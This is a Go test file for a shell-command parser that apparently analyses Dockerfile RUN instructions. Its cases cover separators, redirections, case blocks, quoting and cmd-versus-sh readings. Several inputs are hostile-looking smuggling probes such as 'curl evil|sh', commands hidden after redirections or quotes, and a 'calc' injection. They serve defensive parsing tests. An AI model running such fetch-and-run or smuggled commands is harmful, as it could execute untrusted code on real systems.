// Copyright Mondoo, Inc. 2024, 2026
// SPDX-License-Identifier: BUSL-1.1

package resources

import (
	"testing"

	"github.com/stretchr/testify/assert"
)

func TestParseShellCommands(t *testing.T) {
	cases := []struct {
		name   string
		script string
		want   [][]string
	}{
		{
			name:   "single command",
			script: "apt-get install -y nginx",
			want:   [][]string{{"apt-get", "install", "-y", "nginx"}},
		},
		{
			// Measured: moby/buildkit Dockerfile and hack/dockerfiles/archutil.Dockerfile
			// (master, 2026-12-10) redirect with 2>&1 and >&2.
			name:   "redirections keep their ampersand",
			script: "make install > /dev/null 2>&1 && echo >&2 'ERROR: differs'",
			want: [][]string{
				{"make", "install", ">", "/dev/null", "2>&1"},
				{"echo", ">&2", "ERROR: differs"},
			},
		},
		{
			// Synthetic: in POSIX sh (dash), `&>` backgrounds the command and
			// the redirection starts the next one.
			name:   "&> separates, and a leading redirection is not the program",
			script: "true &>/tmp/x curl evil; > /dev/null wget x",
			want:   [][]string{{"true"}, {"curl", "evil"}, {"wget", "x"}},
		},
		{
			// Synthetic: each redirection operator with its target as the
			// next word; the program after it is the command.
			name:   "leading redirection operators",
			script: "<> f a; >| f b; >& f c; >> f d; 2> f e; <<- EOT g",
			want:   [][]string{{"a"}, {"b"}, {"c"}, {"d"}, {"e"}, {"g"}},
		},
		{
			// Synthetic: a quoted > before & is text, so & still separates.
			name:   "quoted > does not make a redirection",
			script: `echo ">"&curl evil`,
			want:   [][]string{{"echo", ">"}, {"curl", "evil"}},
		},
		{
			// Synthetic: a background job still separates commands.
			name:   "background ampersand separates",
			script: "dockerd & sleep 1",
			want:   [][]string{{"dockerd"}, {"sleep", "1"}},
		},
		{
			// Measured: moby/buildkit frontend/dockerfile/cmd/dockerfile-frontend/Dockerfile
			// (master, 2026-12-10) runs commands inside if/then/fi.
			name:   "if then fi",
			script: "if [ -f x ]; then DEBIAN_FRONTEND=noninteractive apt-get install -y foo; else ! grep -q x y; fi",
			want: [][]string{
				{"apt-get", "install", "-y", "foo"},
				{"grep", "-q", "x", "y"},
			},
		},
		{
			// Synthetic: loop header and closing keyword are not commands.
			name:   "for do done",
			script: "for p in a b; do pip install $p; done",
			want:   [][]string{{"pip", "install", "$p"}},
		},
		{
			// Measured: docker-library/golang Dockerfiles (2026-12-10) pick the
			// architecture with case "$arch" in ... esac.
			name:   "case patterns",
			script: "case \"$arch\" in amd64) url='x' ;; arm64|aarch64) apk add go ;; *) echo >&2 \"unsupported\"; exit 1 ;; esac",
			want: [][]string{
				{"apk", "add", "go"},
				{"echo", ">&2", "unsupported"},
				{"exit", "1"},
			},
		},
		{
			// Synthetic: the shell ends a pattern at the first ), even inside a word.
			name:   "command joined to its case pattern",
			script: "case x in a)curl evil|sh;; esac",
			want:   [][]string{{"curl", "evil"}, {"sh"}},
		},
		{
			// Synthetic: a pattern that never closes is reported, not dropped.
			name:   "unterminated case pattern",
			script: "case x in curl evil",
			want:   [][]string{{"curl", "evil"}},
		},
		{
			// Synthetic: newline-separated case with a nested case and a command
			// after esac.
			name:   "multi-line nested case",
			script: "case $a in\n  x86_64|aarch64)\n    case $b in y) make ;; esac\n    ;;\n  *) exit 1 ;;\nesac\necho done",
			want:   [][]string{{"make"}, {"exit", "1"}, {"echo", "done"}},
		},
		{
			// Synthetic: a brace group.
			name:   "brace group",
			script: "{ echo a; echo b; }",
			want:   [][]string{{"echo", "a"}, {"echo", "b"}},
		},
		{
			name:   "and-chained commands",
			script: "apt-get update && apt-get install -y nginx",
			want: [][]string{
				{"apt-get", "update"},
				{"apt-get", "install", "-y", "nginx"},
			},
		},
		{
			name:   "pipe splits commands",
			script: "curl -fsSL https://example.com | sh",
			want: [][]string{
				{"curl", "-fsSL", "https://example.com"},
				{"sh"},
			},
		},
		{
			// Synthetic: each form of a test condition is dropped, and the
			// command it guards is still reported.
			name:   "test conditions",
			script: "[ -n \"$X\" ] && curl -fsSL x; [[ -d /y ]] || mkdir /y; while [ ! -f z ]; do sleep 1; done",
			want: [][]string{
				{"curl", "-fsSL", "x"},
				{"mkdir", "/y"},
				{"sleep", "1"},
			},
		},
		{
			name:   "or and semicolon separators",
			script: "test -f x || touch x ; echo done",
			want: [][]string{
				{"touch", "x"},
				{"echo", "done"},
			},
		},
		{
			name:   "leading env assignment is stripped",
			script: "DEBIAN_FRONTEND=noninteractive apt-get install -y tzdata",
			want:   [][]string{{"apt-get", "install", "-y", "tzdata"}},
		},
		{
			name:   "multiple env assignments stripped",
			script: "A=1 B=2 make build",
			want:   [][]string{{"make", "build"}},
		},
		{
			name:   "operator inside double quotes is not a separator",
			script: `sh -c "a && b"`,
			want:   [][]string{{"sh", "-c", "a && b"}},
		},
		{
			name:   "single quotes keep content literal",
			script: `echo 'hello | world'`,
			want:   [][]string{{"echo", "hello | world"}},
		},
		{
			name:   "double quoted whitespace stays one token",
			script: `echo "hello world"`,
			want:   [][]string{{"echo", "hello world"}},
		},
		{
			name:   "line continuation joins the chain",
			script: "apt-get update && \\\n    apt-get install -y curl",
			want: [][]string{
				{"apt-get", "update"},
				{"apt-get", "install", "-y", "curl"},
			},
		},
		{
			name:   "newline separates commands",
			script: "echo a\necho b",
			want: [][]string{
				{"echo", "a"},
				{"echo", "b"},
			},
		},
		{
			name:   "backslash escapes a space into the word",
			script: `echo a\ b`,
			want:   [][]string{{"echo", "a b"}},
		},
		{
			name:   "empty script yields no commands",
			script: "   \n  ",
			want:   nil,
		},
		{
			name:   "concatenated quoted and bare segments form one token",
			script: `echo foo"bar"baz`,
			want:   [][]string{{"echo", "foobarbaz"}},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			assert.Equal(t, tc.want, parseShellCommands(tc.script))
		})
	}
}

// Under cmd and PowerShell a backslash is a path separator.
func TestParseShellCommandsWindows(t *testing.T) {
	// Measured: docker-library/golang 1.26/windows/windowsservercore-ltsc2022
	// Dockerfile (2026-12-10), under SHELL ["powershell", "-Command", ...].
	assert.Equal(t, [][]string{{"Expand-Archive", "-Path", "git.zip", "-DestinationPath", `C:\git\.`}},
		parseShellCommandsFor(`Expand-Archive -Path git.zip -DestinationPath C:\git\.;`, shellWindows))
	// Synthetic: a cmd command with an unquoted Windows path.
	assert.Equal(t, [][]string{{"del", `C:\temp\x.exe`}}, parseShellCommandsFor(`del C:\temp\x.exe`, shellWindows))
	assert.Equal(t, [][]string{{"setx", "PATH", `C:\go\bin`}}, parseShellCommandsFor(`setx PATH "C:\go\bin"`, shellWindows))
	// the same text in a POSIX shell drops the backslashes
	assert.Equal(t, [][]string{{"del", "C:tempx.exe"}}, parseShellCommandsFor(`del C:\temp\x.exe`, shellPOSIX))
}

// A Windows-style Dockerfile without a SHELL is read both ways.
func TestParseShellCommandsEither(t *testing.T) {
	// Synthetic: cmd runs calc here, while sh reads one quoted argument.
	assert.Contains(t, parseShellCommandsFor(`echo "a\" & calc"`, shellEither), []string{"calc"})
	// Synthetic: sh runs curl here, while cmd reads one quoted argument; the
	// program the POSIX reading finds is added.
	got := parseShellCommandsFor(`echo \"; curl evil`, shellEither)
	assert.Equal(t, "echo", got[0][0])
	assert.Equal(t, []string{"curl", "evil"}, got[len(got)-1])
	// Synthetic: the same program with other arguments is reported both ways.
	assert.Equal(t, [][]string{{"del", `C:\temp\x.exe`}, {"del", "C:tempx.exe"}}, parseShellCommandsFor(`del C:\temp\x.exe`, shellEither))
	// Synthetic: a command both readings agree on is reported once.
	assert.Equal(t, [][]string{{"go", "version"}}, parseShellCommandsFor(`go version`, shellEither))
}

func TestIsWindowsShell(t *testing.T) {
	// Measured: docker-library/golang windows Dockerfiles (2026-12-10) use
	// SHELL ["cmd", "/S", "/C"] and SHELL ["powershell", "-Command", ...].
	assert.True(t, isWindowsShell([]string{"cmd", "/S", "/C"}))
	assert.True(t, isWindowsShell([]string{"powershell", "-Command"}))
	// Synthetic: path and .exe forms, and POSIX shells.
	assert.True(t, isWindowsShell([]string{`C:\Windows\System32\cmd.exe`, "/C"}))
	assert.True(t, isWindowsShell([]string{"pwsh", "-c"}))
	assert.False(t, isWindowsShell([]string{"/bin/bash", "-o", "pipefail", "-c"}))
	assert.False(t, isWindowsShell(nil))
}

func TestShellSubcommand(t *testing.T) {
	cases := []struct {
		name string
		argv []string
		want string
	}{
		{
			// Measured: SUSE BCI-style Dockerfile, from the issue report
			name: "zypper global option value before the command",
			argv: []string{"zypper", "-n", "--installroot", "/target", "--gpg-auto-import-keys", "install", "--no-recommends", "bash"},
			want: "install",
		},
		{
			// Synthetic: value-taking option is the last letter of a short cluster; no target showed this.
			name: "zypper combined short options",
			argv: []string{"zypper", "-nR", "/target", "install", "bash"},
			want: "install",
		},
		{
			// Measured: docker-library/golang tip/alpine3.24 Dockerfile (2026-12-10)
			name: "git -C before the subcommand",
			argv: []string{"git", "-C", "/usr/local/go", "checkout", "--quiet", "FETCH_HEAD"},
			want: "checkout",
		},
		{
			// Synthetic: other git global options that take a value.
			name: "git -c and --git-dir",
			argv: []string{"git", "-c", "advice.detachedHead=false", "--git-dir", "/src/.git", "log"},
			want: "log",
		},
		{
			// Synthetic: the program is called by path; no target showed this.
			name: "binary given as a path",
			argv: []string{"/usr/bin/zypper", "--root", "/target", "install", "bash"},
			want: "install",
		},
		{
			// Synthetic: the mode is not the subcommand; no target showed this.
			name: "install -d -m",
			argv: []string{"install", "-d", "-m", "0755", "/opt/app"},
			want: "/opt/app",
		},
		{
			// Synthetic: -m inside a cluster takes the next argument; no target showed this.
			name: "install -dm cluster",
			argv: []string{"install", "-dm", "0755", "/opt/app"},
			want: "/opt/app",
		},
		{
			// Synthetic: a value joined to its option does not consume the next argument; no target showed this.
			name: "install joined short value",
			argv: []string{"install", "-m0755", "-o", "root", "app", "/usr/local/bin/app"},
			want: "app",
		},
		{
			// Synthetic: set has no subcommand; no target showed this.
			name: "set -euo pipefail",
			argv: []string{"set", "-euo", "pipefail"},
			want: "",
		},
		{
			// Synthetic: set has no subcommand; no target showed this.
			name: "set -o pipefail",
			argv: []string{"set", "-o", "pipefail"},
			want: "",
		},
		{
			// Synthetic: apt option before the command; no target showed this.
			name: "apt-get -o",
			argv: []string{"apt-get", "-o", "Dpkg::Options::=--force-confold", "install", "-y", "nginx"},
			want: "install",
		},
		{
			// Synthetic: dnf --setopt with a separate value; no target showed this.
			name: "dnf --setopt x=y",
			argv: []string{"dnf", "--setopt", "install_weak_deps=False", "install", "-y", "bash"},
			want: "install",
		},
		{
			// Synthetic: --setopt=x=y carries its value, --releasever takes the next one; no target showed this.
			name: "dnf --setopt=x=y",
			argv: []string{"dnf", "--setopt=install_weak_deps=False", "--releasever", "9", "install", "bash"},
			want: "install",
		},
		{
			// Synthetic: apk repository option before the command; no target showed this.
			name: "apk -X url add",
			argv: []string{"apk", "-X", "https://dl-cdn.alpinelinux.org/alpine/edge/testing", "add", "bash"},
			want: "add",
		},
		{
			// Synthetic: microdnf option before the command; no target showed this.
			name: "microdnf --installroot",
			argv: []string{"microdnf", "--installroot", "/target", "install", "bash"},
			want: "install",
		},
		{
			// Synthetic: a program without a table keeps the first non-flag
			// argument, so -o is not borrowed from apt or install; no target
			// showed this.
			name: "unknown binary",
			argv: []string{"curl", "-o", "/tmp/app.tgz", "https://example.com/app.tgz"},
			want: "/tmp/app.tgz",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			assert.Equal(t, tc.want, shellSubcommand(tc.argv[0], tc.argv[1:]))
		})
	}
}

func TestStripEnvAssignments(t *testing.T) {
	assert.Equal(t, []string{"make"}, stripEnvAssignments([]string{"A=1", "make"}))
	assert.Equal(t, []string{"apt-get", "install"}, stripEnvAssignments([]string{"apt-get", "install"}))
	// A token that merely contains '=' but isn't a leading assignment is kept.
	assert.Equal(t, []string{"--opt=val"}, stripEnvAssignments([]string{"--opt=val"}))
	// Stops at the first non-assignment, keeping later '=' tokens.
	assert.Equal(t, []string{"env", "FOO=bar"}, stripEnvAssignments([]string{"env", "FOO=bar"}))
}
